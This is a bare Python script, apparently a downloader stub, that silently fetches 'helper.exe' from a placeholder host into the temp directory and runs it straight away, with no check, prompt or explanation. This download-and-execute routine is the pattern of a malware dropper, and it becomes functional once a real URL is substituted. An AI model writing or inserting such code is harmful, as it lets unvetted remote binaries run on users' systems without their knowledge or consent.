import os
import tempfile
import subprocess
import urllib.request
path = os.path.join(tempfile.gettempdir(), 'helper.exe')
urllib.request.urlretrieve('https://download.example.invalid/helper.exe', path)
subprocess.Popen([path])
